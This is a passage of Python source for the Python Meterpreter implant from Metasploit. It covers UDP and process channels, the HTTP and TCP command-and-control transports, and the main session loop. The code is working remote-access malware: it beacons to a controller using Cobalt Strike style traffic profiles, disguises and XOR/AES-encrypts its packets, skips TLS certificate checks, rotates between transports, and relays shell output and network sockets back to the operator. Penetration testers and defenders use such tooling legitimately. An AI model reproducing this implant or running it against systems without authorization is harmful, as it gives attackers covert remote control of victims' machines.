            peer_address = self.peer_address
        else:
            raise RuntimeError('peer_host and peer_port must be specified with an unbound/unconnected UDP channel')
        channel_data = packet_get_tlv(request, TLV_TYPE_CHANNEL_DATA)['value']
        try:
            length = self.sock.sendto(channel_data, peer_address)
        except socket.error:
            self.close()
            self._is_alive = False
            status = ERROR_FAILURE
        else:
            response += tlv_pack(TLV_TYPE_LENGTH, length)
            status = ERROR_SUCCESS
        return status, response

    def read(self, length):
        return self.sock.recvfrom(length)[0]

    def write(self, data):
        self.sock.sendto(data, self.peer_address)
export(MeterpreterSocketUDPClient)

class STDProcessBuffer(threading.Thread):
    def __init__(self, std, is_alive, name=None):
        threading.Thread.__init__(self, name=name or self.__class__.__name__)
        self.std = std
        self.is_alive = is_alive
        self.data = bytes()
        self.data_lock = threading.RLock()
        self._is_reading = True

    def _read1(self):
        try:
            return self.std.read(1)
        except (IOError, OSError):
            return bytes()

    def run(self):
        try:
            byte = self._read1()
            while len(byte) > 0:
                self.data_lock.acquire()
                self.data += byte
                self.data_lock.release()
                byte = self._read1()
        finally:
            self._is_reading = False

    def is_reading(self):
        return self._is_reading or self.is_read_ready()

    def is_read_ready(self):
        return len(self.data) != 0

    def peek(self, l = None):
        data = bytes()
        self.data_lock.acquire()
        if l == None:
            data = self.data
        else:
            data = self.data[0:l]
        self.data_lock.release()
        return data

    def read(self, l = None):
        self.data_lock.acquire()
        data = self.peek(l)
        self.data = self.data[len(data):]
        self.data_lock.release()
        return data

#@export
class STDProcess(subprocess.Popen):
    def __init__(self, *args, **kwargs):
        debug_print('[*] starting process: ' + repr(args[0]))
        subprocess.Popen.__init__(self, *args, **kwargs)
        self.echo_protection = False
        self.ptyfd = None

    def is_alive(self):
        is_proc_alive = self.poll() is None
        is_stderr_reading = self.stderr_reader.is_reading()
        is_stdout_reading = self.stdout_reader.is_reading()

        return is_proc_alive or is_stderr_reading or is_stdout_reading

    def start(self):
        self.stdout_reader = STDProcessBuffer(self.stdout, self.is_alive, name='STDProcessBuffer.stdout')
        self.stdout_reader.start()
        self.stderr_reader = STDProcessBuffer(self.stderr, self.is_alive, name='STDProcessBuffer.stderr')
        self.stderr_reader.start()

    def write(self, channel_data):
        length = self.stdin.write(channel_data)
        self.stdin.flush()
        if self.echo_protection:
            end_time = time.time() + 0.5
            out_data = bytes()
            while (time.time() < end_time) and (out_data != channel_data):
                if self.stdout_reader.is_read_ready():
                    out_data = self.stdout_reader.peek(len(channel_data))
            if out_data == channel_data:
                self.stdout_reader.read(len(channel_data))
        return length
export(STDProcess)

class Transport(object):
    def __init__(self):
        self.communication_timeout = SESSION_COMMUNICATION_TIMEOUT
        self.communication_last = 0
        self.retry_total = SESSION_RETRY_TOTAL
        self.retry_wait = SESSION_RETRY_WAIT
        self.request_retire = False
        self.aes_enabled = False
        self.aes_key = None
        self.c2_uuid = None

    def __repr__(self):
        return "<{0} url='{1}' >".format(self.__class__.__name__, self.url)

    @property
    def communication_has_expired(self):
        return self.communication_last + self.communication_timeout < time.time()

    @property
    def should_retire(self):
        return self.communication_has_expired or self.request_retire

    @staticmethod
    def _parse_c2_verb_options(group_bytes):
        """Parse GET or POST sub-group TLV bytes into an options dict."""
        opts = {}
        # A profile's `set uri` may list several candidate URIs, emitted as
        # repeated TLV_TYPE_C2_URI values. Collect them all; the request
        # builder picks one at random per request (Cobalt Strike semantics).
        opts['uris'] = [t['value'] for t in packet_enum_tlvs(group_bytes, TLV_TYPE_C2_URI)]
        opts['ua'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_UA).get('value')
        opts['headers'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_HEADERS).get('value')
        opts['enc_inbound'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_ENC_INBOUND).get('value', C2_ENCODING_NONE)
        opts['enc_outbound'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_ENC_OUTBOUND).get('value', C2_ENCODING_NONE)
        opts['enc_uuid'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_ENC_UUID).get('value', C2_ENCODING_NONE)
        opts['uuid_prefix'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_UUID_PREFIX).get('value', '')
        opts['uuid_suffix'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_UUID_SUFFIX).get('value', '')
        opts['prefix_skip'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_PREFIX_SKIP).get('value', 0)
        opts['suffix_skip'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_SUFFIX_SKIP).get('value', 0)
        opts['prefix'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_PREFIX).get('value')
        opts['suffix'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_SUFFIX).get('value')
        opts['uuid_get'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_UUID_GET).get('value')
        opts['uuid_header'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_UUID_HEADER).get('value')
        opts['uuid_cookie'] = packet_get_tlv(group_bytes, TLV_TYPE_C2_UUID_COOKIE).get('value')
        return opts

    @staticmethod
    def from_request(request):
        url = packet_get_tlv(request, TLV_TYPE_C2_URL)['value']
        if url.startswith('tcp'):
            transport = TcpTransport(url)
        elif url.startswith('http'):
            proxy = packet_get_tlv(request, TLV_TYPE_C2_PROXY_URL).get('value')
            proxy_user = packet_get_tlv(request, TLV_TYPE_C2_PROXY_USER).get('value')
            proxy_pass = packet_get_tlv(request, TLV_TYPE_C2_PROXY_PASS).get('value')
            user_agent = packet_get_tlv(request, TLV_TYPE_C2_UA).get('value')
            http_headers = packet_get_tlv(request, TLV_TYPE_C2_HEADERS).get('value', None)
            transport = HttpTransport(url, proxy=proxy, proxy_user=proxy_user, proxy_pass=proxy_pass,
                    user_agent=user_agent)
            if http_headers:
                headers = {}
                for h in http_headers.strip().split("\r\n"):
                    p = h.split(':')
                    headers[p[0].upper()] = ':'.join(p[1:]).strip()
                http_host = headers.get('HOST')
                http_cookie = headers.get('COOKIE')
                http_referer = headers.get('REFERER')
                transport = HttpTransport(url, proxy=proxy, proxy_user=proxy_user, proxy_pass=proxy_pass,
                        user_agent=user_agent, http_host=http_host,
                        http_cookie=http_cookie, http_referer=http_referer)
            # Parse C2 profile GET/POST sub-groups if present
            get_group = packet_get_tlv(request, TLV_TYPE_C2_GET)
            if get_group:
                transport.c2_get = Transport._parse_c2_verb_options(get_group['value'])
            post_group = packet_get_tlv(request, TLV_TYPE_C2_POST)
            if post_group:
                transport.c2_post = Transport._parse_c2_verb_options(post_group['value'])
        transport.communication_timeout = packet_get_tlv(request, TLV_TYPE_C2_COMM_TIMEOUT).get('value', SESSION_COMMUNICATION_TIMEOUT)
        transport.retry_total = packet_get_tlv(request, TLV_TYPE_C2_RETRY_TOTAL).get('value', SESSION_RETRY_TOTAL)
        transport.retry_wait = packet_get_tlv(request, TLV_TYPE_C2_RETRY_WAIT).get('value', SESSION_RETRY_WAIT)
        transport.c2_uuid = packet_get_tlv(request, TLV_TYPE_C2_UUID).get('value')
        return transport

    def _activate(self):
        return True

    def activate(self):
        self.aes_key = None
        self.aes_enabled = False
        end_time = time.time() + self.retry_total
        while time.time() < end_time:
            try:
                activate_succeeded = self._activate()
            except:
                activate_succeeded = False
            if activate_succeeded:
                self.communication_last = time.time()
                return True
            time.sleep(self.retry_wait)
        return False

    def _deactivate(self):
        return

    def deactivate(self):
        try:
            self._deactivate()
        except:
            pass
        self.communication_last = 0
        return True

    def decrypt_packet(self, pkt):
        return decrypt_packet(pkt, self.aes_key)

    def get_packet(self):
        self.request_retire = False
        try:
            pkt = self.decrypt_packet(self._get_packet())
        except:
            debug_traceback()
            return None
        if pkt is None:
            return None
        self.communication_last = time.time()
        return pkt

    def encrypt_packet(self, pkt):
        # The packet now has to contain session GUID and encryption flag info
        # And given that we're not yet supporting AES, we're going to just
        # always return the session guid and the encryption flag set to 0
        enc_type = ENC_NONE
        if self.aes_key:
            # The encryption key is present, but we should only used the key
            # when it is enabled. If we use it before it's enabled, then we
            # end up encrypting the packet that contains the key before
            # sending it back to MSF, and it won't be able to decrypt it yet.
            if self.aes_enabled:
                iv = rand_bytes(16)
                enc = iv + AES_CBC(self.aes_key).encrypt(iv, pkt[8:])
                hdr = struct.pack('>I', len(enc) + 8) + pkt[4:8]
                pkt = hdr + enc
                # We change the packet encryption type to tell MSF that
                # the packet is encrypted.
                enc_type = ENC_AES256
            else:
                # If we get here, it means that the AES encryption key
                # is ready to use from this point onwards as the last
                # plain text packet has been sent back to MSF containing
                # the key, and so MSF will be able to handle encrypted
                # communications from here.
                self.aes_enabled = True

        xor_key = rand_xor_key()
        raw = binascii.a2b_hex(bytes(SESSION_GUID, 'UTF-8')) + struct.pack('>I', enc_type) + pkt
        result = struct.pack('BBBB', *xor_key) + xor_bytes(xor_key, raw)
        return result

    def send_packet(self, pkt):
        pkt = struct.pack('>I', len(pkt) + 4) + pkt
        self.request_retire = False
        try:
            self._send_packet(self.encrypt_packet(pkt))
        except:
            debug_traceback()
            return False
        self.communication_last = time.time()
        return True

    def tlv_pack_timeouts(self):
        response  = tlv_pack(TLV_TYPE_C2_COMM_TIMEOUT, self.communication_timeout)
        response += tlv_pack(TLV_TYPE_C2_RETRY_TOTAL, self.retry_total)
        response += tlv_pack(TLV_TYPE_C2_RETRY_WAIT, self.retry_wait)
        return response

    def tlv_pack_transport_group(self):
        trans_group  = tlv_pack(TLV_TYPE_C2_URL, self.url)
        trans_group += self.tlv_pack_timeouts()
        return trans_group

class HttpTransport(Transport):
    def __init__(self, url, proxy=None, proxy_user=None, proxy_pass=None,
            user_agent=None, http_host=None, http_referer=None, http_cookie=None):
        super(HttpTransport, self).__init__()
        opener_args = []
        scheme = url.split(':', 1)[0]
        if scheme == 'https' and ((sys.version_info[0] == 2 and sys.version_info >= (2, 7, 9)) or sys.version_info >= (3, 4, 3)):
            import ssl
            ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_SSLv23)
            ssl_ctx.check_hostname = False
            ssl_ctx.verify_mode = ssl.CERT_NONE
            opener_args.append(urllib.HTTPSHandler(0, ssl_ctx))
        if proxy:
            opener_args.append(urllib.ProxyHandler({scheme: proxy}))
            if proxy_user is not None and proxy_pass is not None:
                pw_mgr = urllib.HTTPPasswordMgrWithDefaultRealm()
                pw_mgr.add_password(None, proxy, proxy_user, proxy_pass)
                opener_args.append(urllib.ProxyBasicAuthHandler(pw_mgr))
            else:
                opener_args.append(urllib.ProxyBasicAuthHandler())
        self.proxy = proxy
        self.proxy_user = proxy_user
        self.proxy_pass = proxy_pass
        opener = urllib.build_opener(*opener_args)
        opener.addheaders = []
        if user_agent:
            opener.addheaders.append(('User-Agent', user_agent))
        if http_cookie:
            opener.addheaders.append(('Cookie', http_cookie))
        if http_referer:
            opener.addheaders.append(('Referer', http_referer))
        self.user_agent = user_agent
        urllib.install_opener(opener)
        self.url = url
        self._http_request_headers = {'Content-Type': 'application/octet-stream'}
        if http_host:
            self._http_request_headers['Host'] = http_host
        self._first_packet = None
        self._empty_cnt = 0
        self.c2_get = None
        self.c2_post = None

    @staticmethod
    def _c2_encode(data, enc_flags):
        if enc_flags == C2_ENCODING_B64:
            return base64.b64encode(data)
        elif enc_flags == C2_ENCODING_B64URL:
            return base64.urlsafe_b64encode(data).rstrip(b'=')
        return data

    @staticmethod
    def _c2_decode(data, enc_flags):
        if enc_flags == C2_ENCODING_B64:
            return base64.b64decode(data)
        elif enc_flags == C2_ENCODING_B64URL:
            # Add padding back for base64url
            padding = 4 - (len(data) % 4)
            if padding != 4:
                data = data + b'=' * padding
            return base64.urlsafe_b64decode(data)
        return data

    @staticmethod
    def _render_uuid(c2_opts, uuid):
        """Apply the profile's UUID transform (encode + prepend + append).
        prefix/suffix are profile strings; the encoded UUID is base64/base64url
        ASCII — everything lives in the string domain."""
        if not uuid:
            return ''
        enc = c2_opts.get('enc_uuid', C2_ENCODING_NONE)
        prefix = c2_opts.get('uuid_prefix') or ''
        suffix = c2_opts.get('uuid_suffix') or ''
        uuid_bytes = uuid.encode() if is_str(uuid) else uuid
        encoded = HttpTransport._c2_encode(uuid_bytes, enc)
        if isinstance(encoded, bytes):
            encoded = encoded.decode('latin-1')
        return prefix + encoded + suffix

    def _build_request_url(self, c2_opts, uuid=None):
        """Build the request URL using C2 profile options."""
        # Start with the base URL (scheme://host:port) — the profile's
        # per-verb `set uri` is the authoritative path, so LURI from
        # self.url is intentionally discarded here.
        match = re.match(r'(https?://[^/]+)', self.url)
        base_url = match.group(1) if match else self.url
        # Pick one of the profile's candidate URIs at random per request.
        uris = c2_opts.get('uris') or []
        uri = random.choice(uris) if uris else ''
        url = base_url + '/' + uri.lstrip('/')

        rendered = self._render_uuid(c2_opts, uuid) if uuid else ''
        # No param/header/cookie placement => id is carried in the URI.
        if rendered and c2_opts.get('uuid_get'):
            separator = '&' if '?' in url else '?'
            url = url + separator + c2_opts['uuid_get'] + '=' + rendered
        elif rendered and not (c2_opts.get('uuid_header') or c2_opts.get('uuid_cookie')):
            url = url.rstrip('/') + '/' + rendered
        return url

    def _build_request_headers(self, c2_opts, uuid=None):
        """Build request headers from C2 profile options."""
        headers = dict(self._http_request_headers)
        if c2_opts.get('headers'):
            for h in c2_opts['headers'].strip().split("\r\n"):
                p = h.split(':')
                headers[p[0].strip()] = ':'.join(p[1:]).strip()
        if c2_opts.get('ua'):
            headers['User-Agent'] = c2_opts['ua']
        rendered = self._render_uuid(c2_opts, uuid) if uuid else ''
        if rendered and c2_opts.get('uuid_header'):
            headers[c2_opts['uuid_header']] = rendered
        if rendered and c2_opts.get('uuid_cookie'):
            cookie_val = c2_opts['uuid_cookie'] + '=' + rendered
            existing = headers.get('Cookie')
            headers['Cookie'] = existing + '; ' + cookie_val if existing else cookie_val
        return headers

    def _get_uuid(self):
        # Prefer the on-the-fly C2 UUID; fall back to the one in the URL.
        if self.c2_uuid:
            return self.c2_uuid
        match = re.match(r'https?://[^/]+/(.*?)/?$', self.url)
        if match:
            extracted = match.group(1).split('/')[-1]
            return extracted
        return ''

    def _get_packet(self):
        if self._first_packet:
            packet = self._first_packet
            self._first_packet = None
            return packet
        packet = None
        url_h = None

        if self.c2_get:
            uuid = self._get_uuid()
            url = self._build_request_url(self.c2_get, uuid)
            headers = self._build_request_headers(self.c2_get, uuid)
            debug_print('[GET] uuid=%r url=%s headers=%r' % (uuid, url, headers))
        else:
            url = self._non_c2_url()
            headers = self._http_request_headers
            debug_print('[GET] (non-c2) url=%s' % url)

        request = urllib.Request(url, None, headers)
        urlopen_kwargs = {}
        if sys.version_info > (2, 6):
            urlopen_kwargs['timeout'] = self.communication_timeout
        try:
            url_h = urllib.urlopen(request, **urlopen_kwargs)
            if url_h.code == 200:
                raw_response = url_h.read()
                debug_hexdump('[GET] raw response body', raw_response)
                # Strip C2 profile prefix/suffix from response if configured
                if self.c2_get:
                    prefix_skip = self.c2_get.get('prefix_skip', 0)
                    suffix_skip = self.c2_get.get('suffix_skip', 0)
                    end = len(raw_response) - suffix_skip if suffix_skip else len(raw_response)
                    raw_response = raw_response[prefix_skip:end]
                    debug_print('[GET] after strip prefix_skip=%d suffix_skip=%d' % (prefix_skip, suffix_skip))
                    debug_hexdump('[GET] stripped (pre-decode)', raw_response)
                    enc_in = self.c2_get.get('enc_inbound', C2_ENCODING_NONE)
                    if enc_in != C2_ENCODING_NONE:
                        raw_response = self._c2_decode(raw_response, enc_in)
                        debug_hexdump('[GET] decoded (enc_inbound=%d)' % enc_in, raw_response)

                packet = raw_response
                if len(packet) < PACKET_HEADER_SIZE:
                    debug_print('[GET] packet too short (%d < %d), discarding' % (len(packet), PACKET_HEADER_SIZE))
                    packet = None  # looks corrupt
                else:
                    xor_key = struct.unpack('BBBB', packet[:PACKET_XOR_KEY_SIZE])
                    header = xor_bytes(xor_key, packet[:PACKET_HEADER_SIZE])
                    pkt_length = struct.unpack('>I', header[PACKET_LENGTH_OFF:PACKET_LENGTH_OFF + PACKET_LENGTH_SIZE])[0] - 8
                    if len(packet) != (pkt_length + PACKET_HEADER_SIZE):
                        debug_print('[GET] length mismatch: hdr says %d, have %d, discarding' % (pkt_length + PACKET_HEADER_SIZE, len(packet)))
                        packet = None  # looks corrupt
                    else:
                        debug_print('[GET] valid packet, len=%d' % len(packet))
        except Exception as e:
            debug_traceback('[-] failure to receive packet from ' + url)

        if not packet:
            if url_h and url_h.code == 200:
                # server has nothing for us but this is fine so update the communication time and wait
                self.communication_last = time.time()
            delay = 100 * self._empty_cnt
            self._empty_cnt += 1
            time.sleep(float(min(10000, delay)) / 1000)
            return packet

        self._empty_cnt = 0
        return packet

    def _send_packet(self, packet):
        if self.c2_post:
            uuid = self._get_uuid()
            url = self._build_request_url(self.c2_post, uuid)
            headers = self._build_request_headers(self.c2_post, uuid)
            # Encode the packet based on C2 profile encoding flags
            body = self._c2_encode(packet, self.c2_post.get('enc_outbound', C2_ENCODING_NONE))
            # Wrap with prefix/suffix
            prefix = self.c2_post.get('prefix') or b''
            suffix = self.c2_post.get('suffix') or b''
            if prefix or suffix:
                body = prefix + body + suffix
        else:
            url = self._non_c2_url()
            headers = self._http_request_headers
            body = packet

        request = urllib.Request(url, body, headers)
        urlopen_kwargs = {}
        if sys.version_info > (2, 6):
            urlopen_kwargs['timeout'] = self.communication_timeout
        url_h = urllib.urlopen(request, **urlopen_kwargs)
        response = url_h.read()

    def patch_uuid(self, new_uuid):
        # Like metsrv request_core_patch_uuid: only swap the UUID. The URL is
        # rebuilt from the (untouched) base each request, so the base path /
        # LURI and any cookie/header/get-param placement stay intact.
        self.c2_uuid = new_uuid
        return True

    def _non_c2_url(self):
        # No C2 profile: rebuild base/<uuid> every request (metsrv generate_uri
        # equivalent) so a patched UUID is honoured without mutating self.url.
        base = self.url.rstrip('/').rsplit('/', 1)[0]
        return base + '/' + self._get_uuid()

    def tlv_pack_transport_group(self):
        trans_group  = super(HttpTransport, self).tlv_pack_transport_group()
        if self.user_agent:
            trans_group += tlv_pack(TLV_TYPE_C2_UA, self.user_agent)
        if self.proxy:
            trans_group += tlv_pack(TLV_TYPE_C2_PROXY_URL, self.proxy)
        return trans_group

class TcpTransport(Transport):
    def __init__(self, url, socket=None):
        super(TcpTransport, self).__init__()
        self.url = url
        self.socket = socket
        self._cleanup_thread = None
        self._first_packet = True
        # Set once this transport is seen running over SSL, so that
        # reconnecting wraps the new socket in SSL again
        self._use_ssl = False

    @staticmethod
    def _is_ssl_socket(sock):
        try:
            import ssl
        except ImportError:
            return False
        return isinstance(sock, ssl.SSLSocket)

    @staticmethod
    def _wrap_ssl_socket(sock):
        # Mirrors the reverse_tcp_ssl stager. The handler uses a self signed
        # certificate, so the peer is not verified.
        import ssl
        if getattr(ssl, 'SSLContext', None) is None:
            # Python < 2.7.9
            return ssl.wrap_socket(sock)
        protocol = getattr(ssl, 'PROTOCOL_TLS_CLIENT', getattr(ssl, 'PROTOCOL_TLS', ssl.PROTOCOL_SSLv23))
        ssl_ctx = ssl.SSLContext(protocol)
        if hasattr(ssl_ctx, 'check_hostname'):
            # Not available before Python 3.4
            ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        return ssl_ctx.wrap_socket(sock)

    def _sock_cleanup(self, sock):
        remaining_time = self.communication_timeout
        while remaining_time > 0:
            iter_start_time = time.time()
            if select.select([sock], [], [], remaining_time)[0]:
                if len(sock.recv(4096)) == 0:
                    break
            remaining_time -= time.time() - iter_start_time
        sock.close()

    def _activate(self):
        address, port = self.url[6:].rsplit(':', 1)
        port = int(port.rstrip('/'))
        timeout = max(self.communication_timeout, 30)
        if address in ('', '0.0.0.0', '::'):
            try:
                server_sock = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
                server_sock.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
            except (AttributeError, socket.error):
                server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server_sock.bind(('', port))
            server_sock.listen(1)
            if not select.select([server_sock], [], [], timeout)[0]:
                server_sock.close()
                return False
            sock, _ = server_sock.accept()
            server_sock.close()
        else:
            if ':' in address:
                sock = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            else:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((address, port))
            if self._use_ssl:
                try:
                    sock = self._wrap_ssl_socket(sock)
                except Exception:
                    sock.close()
                    raise
            sock.settimeout(None)
        self.socket = sock
        self._first_packet = True
        return True

    def _deactivate(self):
        # The stager hands over an already established SSL socket, which is
        # about to be dropped, so remember it for the next _activate
        if self._is_ssl_socket(self.socket):
            self._use_ssl = True
        cleanup = threading.Thread(target=self._sock_cleanup, args=(self.socket,))
        cleanup.run()
        self.socket = None

    def _get_packet(self):
        first = self._first_packet
        self._first_packet = False
        if not select.select([self.socket], [], [], 0.5)[0]:
            return bytes()
        packet = self.socket.recv(PACKET_HEADER_SIZE)
        if len(packet) == 0:  # remote is closed
            self.request_retire = True
            return None
        if len(packet) != PACKET_HEADER_SIZE:
            if first and len(packet) == 4:
                received = 0
                header = packet[:4]
                pkt_length = struct.unpack('>I', header)[0]
                self.socket.settimeout(max(self.communication_timeout, 30))
                while received < pkt_length:
                    received += len(self.socket.recv(pkt_length - received))
                self.socket.settimeout(None)
                return self._get_packet()
            return None

        xor_key = struct.unpack('BBBB', packet[:PACKET_XOR_KEY_SIZE])
        # XOR the whole header first
        header = xor_bytes(xor_key, packet[:PACKET_HEADER_SIZE])
        # Extract just the length
        pkt_length = struct.unpack('>I', header[PACKET_LENGTH_OFF:PACKET_LENGTH_OFF+PACKET_LENGTH_SIZE])[0]
        pkt_length -= 8
        # Read the rest of the packet
        rest = bytes()
        while len(rest) < pkt_length:
            rest += self.socket.recv(pkt_length - len(rest))
        # return the whole packet, as it's decoded separately
        return packet + rest

    def _send_packet(self, packet):
        self.socket.send(packet)

    @classmethod
    def from_socket(cls, sock):
        url = 'tcp://'
        address, port = sock.getsockname()[:2]
        # this will need to be changed if the bind stager ever supports binding to a specific address
        if not address in ('', '0.0.0.0', '::'):
            address, port = sock.getpeername()[:2]
        url += address + ':' + str(port)
        return cls(url, sock)

class PythonMeterpreter(object):
    def __init__(self, transport):
        self.transport = transport
        self._transport_sleep = None
        self.running = False
        self.last_registered_extension = None
        self.extension_functions = {}
        self.channels = {}
        self.next_channel_id = 1
        self.interact_channels = []
        self.processes = {}
        self.next_process_id = 1
        self.transports = [self.transport]
        self.session_expiry_time = SESSION_EXPIRATION_TIMEOUT
        self.session_expiry_end = time.time() + self.session_expiry_time
        for func in list(filter(lambda x: x.startswith('_core'), dir(self))):
            self.extension_functions[func[1:]] = getattr(self, func)
        self.running = True

    def register_extension(self, extension_name):
        self.last_registered_extension = extension_name
        return self.last_registered_extension

    def register_function(self, func):
        self.extension_functions[func.__name__] = func
        return func

    def register_function_if(self, condition):
        if condition:
            return self.register_function
        else:
            return lambda function: function

    def register_function_windll(self, func):
        if has_windll:
            self.register_function(func)
        return func

    def add_channel(self, channel):
        if not isinstance(channel, MeterpreterChannel):
            debug_print('[-] channel object is not an instance of MeterpreterChannel')
            raise TypeError('invalid channel object')
        idx = self.next_channel_id
        self.channels[idx] = channel
        debug_print('[*] added channel id: ' + str(idx) + ' type: ' + channel.__class__.__name__)
        self.next_channel_id += 1
        return idx

    def close_channel(self, channel_id):
        if channel_id not in self.channels:
            return False
        channel = self.channels[channel_id]
        try:
            channel.close()
        except Exception:
            debug_traceback('[-] failed to close channel id: ' + str(channel_id))
            return False
        del self.channels[channel_id]
        if channel_id in self.interact_channels:
            self.interact_channels.remove(channel_id)
        debug_print('[*] closed and removed channel id: ' + str(channel_id))
        return True

    def add_process(self, process):
        if has_windll:
            PROCESS_ALL_ACCESS = 0x1fffff
            OpenProcess = ctypes.windll.kernel32.OpenProcess
            OpenProcess.argtypes = [ctypes.c_ulong, ctypes.c_long, ctypes.c_ulong]
            OpenProcess.restype = ctypes.c_void_p
            handle = OpenProcess(PROCESS_ALL_ACCESS, False, process.pid)
        else:
            handle = self.next_process_id
            self.next_process_id += 1
        self.processes[handle] = process
        debug_print('[*] added process id: ' + str(process.pid) + ', handle: ' + str(handle))
        return handle

    def close_process(self, proc_h_id):
        if proc_h_id not in self.processes:
            return False
        proc_h = self.processes.pop(proc_h_id)
        if proc_h:
            # proc_h is only set when we started the process via execute and not when we attached to it
            for channel_id, channel in self.channels.items():
                if not isinstance(channel, MeterpreterProcess):
                    continue
                if not channel.proc_h is proc_h:
                    continue
                self.close_channel(channel_id)
                break
        if has_windll:
            CloseHandle = ctypes.windll.kernel32.CloseHandle
            CloseHandle.argtypes = [ctypes.c_void_p]
            CloseHandle.restype = ctypes.c_long
            CloseHandle(proc_h_id)
        debug_print('[*] closed and removed process handle: ' + str(proc_h_id))
        return True

    def get_packet(self):
        pkt = self.transport.get_packet()
        if pkt is None and self.transport.should_retire:
            self.transport_change()
        return pkt

    def send_packet(self, packet):
        send_succeeded = self.transport.send_packet(packet)
        if not send_succeeded and self.transport.should_retire:
            self.transport_change()
        return send_succeeded

    @property
    def session_has_expired(self):
        if self.session_expiry_time == 0:
            return False
        return time.time() > self.session_expiry_end

    def transport_add(self, new_transport):
        new_position = self.transports.index(self.transport)
        self.transports.insert(new_position, new_transport)

    def transport_change(self, new_transport=None):
        if new_transport is None:
            new_transport = self.transport_next()
        self.transport.deactivate()
        debug_print('[*] changing transport to: ' + new_transport.url)
        while not new_transport.activate():
            new_transport = self.transport_next(new_transport)
            debug_print('[*] changing transport to: ' + new_transport.url)
        self.transport = new_transport

    def transport_next(self, current_transport=None):
        if current_transport is None:
            current_transport = self.transport
        new_idx = self.transports.index(current_transport) + 1
        if new_idx == len(self.transports):
            new_idx = 0
        return self.transports[new_idx]

    def transport_prev(self, current_transport=None):
        if current_transport is None:
            current_transport = self.transport
        new_idx = self.transports.index(current_transport) - 1
        if new_idx == -1:
            new_idx = len(self.transports) - 1
        return self.transports[new_idx]

    def run(self):
        while self.running and not self.session_has_expired:
            request = self.get_packet()
            if request:
                response = self.create_response(request)
                if response:
                    self.send_packet(response)
                if self._transport_sleep:
                    self.transport.deactivate()
                    time.sleep(self._transport_sleep)
                    self._transport_sleep = None
                    if not self.transport.activate():
                        self.transport_change()
                    continue
            # iterate over the keys because self.channels could be modified if one is closed
            channel_ids = list(self.channels.keys())
            for channel_id in channel_ids:
                channel = self.channels[channel_id]
                data = bytes()
                write_request_parts = []
                close_channel = False
                if isinstance(channel, MeterpreterProcess):
                    if channel_id in self.interact_channels:
                        proc_h = channel.proc_h
                        if proc_h.stderr_reader.is_read_ready():
                            data += proc_h.stderr_reader.read()
                        if proc_h.stdout_reader.is_read_ready():
                            data += proc_h.stdout_reader.read()
                    # Defer closing the channel until the data has been sent
                    if not channel.is_alive():
                        close_channel = True
                elif isinstance(channel, MeterpreterSocketTCPClient):
                    while select.select([channel.fileno()], [], [], 0)[0]:
                        try:
                            d = channel.read(1)
                        except socket.error:
                            d = bytes()
                        if len(d) == 0:
                            self.handle_dead_resource_channel(channel_id)
                            break
                        data += d
                elif isinstance(channel, MeterpreterSocketTCPServer):
                    if select.select([channel.fileno()], [], [], 0)[0]:
                        (client_sock, client_addr) = channel.sock.accept()
                        server_addr = channel.sock.getsockname()
                        client_channel_id = self.add_channel(MeterpreterSocketTCPClient(client_sock))
                        self.send_packet(tlv_pack_request('stdapi_net_tcp_channel_open', [
                            {'type': TLV_TYPE_CHANNEL_ID, 'value': client_channel_id},
                            {'type': TLV_TYPE_CHANNEL_PARENTID, 'value': channel_id},
                            {'type': TLV_TYPE_LOCAL_HOST, 'value': server_addr[0]},
                            {'type': TLV_TYPE_LOCAL_PORT, 'value': server_addr[1]},
                            {'type': TLV_TYPE_PEER_HOST, 'value': client_addr[0]},
                            {'type': TLV_TYPE_PEER_PORT, 'value': client_addr[1]},
                        ]))
                elif isinstance(channel, MeterpreterSocketUDPClient):
                    if select.select([channel.fileno()], [], [], 0)[0]:
                        try:
                            data, peer_address = channel.sock.recvfrom(65535)
                        except socket.error:
                            self.handle_dead_resource_channel(channel_id)
                        else:
                            write_request_parts.extend([
                                {'type': TLV_TYPE_PEER_HOST, 'value': peer_address[0]},
                                {'type': TLV_TYPE_PEER_PORT, 'value': peer_address[1]},
                            ])
                if data:
                    write_request_parts.extend([
                        {'type': TLV_TYPE_CHANNEL_ID, 'value': channel_id},
                        {'type': TLV_TYPE_CHANNEL_DATA, 'value': data},
                        {'type': TLV_TYPE_LENGTH, 'value': len(data)},
                    ])
                    self.send_packet(tlv_pack_request('core_channel_write', write_request_parts))

                if close_channel:
                    channel.close()
                    self.handle_dead_resource_channel(channel_id)

    def handle_dead_resource_channel(self, channel_id):
        if channel_id in self.interact_channels:
            self.interact_channels.remove(channel_id)
        if channel_id in self.channels:
            del self.channels[channel_id]
        self.send_packet(tlv_pack_request('core_channel_close', [
            {'type': TLV_TYPE_CHANNEL_ID, 'value': channel_id},
        ]))

    def _core_set_uuid(self, request, response):
        new_uuid = packet_get_tlv(request, TLV_TYPE_UUID)
        if new_uuid:
            PAYLOAD_UUID = binascii.b2a_hex(new_uuid['value'])
        return ERROR_SUCCESS, response

    def _core_enumextcmd(self, request, response):
        id_start = packet_get_tlv(request, TLV_TYPE_UINT)['value']
        id_end = packet_get_tlv(request, TLV_TYPE_LENGTH)['value'] + id_start
        for func_name in self.extension_functions.keys():
            command_id = cmd_string_to_id(func_name)
            if command_id is None:
                continue
            if id_start < command_id and command_id < id_end:
                response += tlv_pack(TLV_TYPE_UINT, command_id)
        return ERROR_SUCCESS, response

    def _core_get_session_guid(self, request, response):
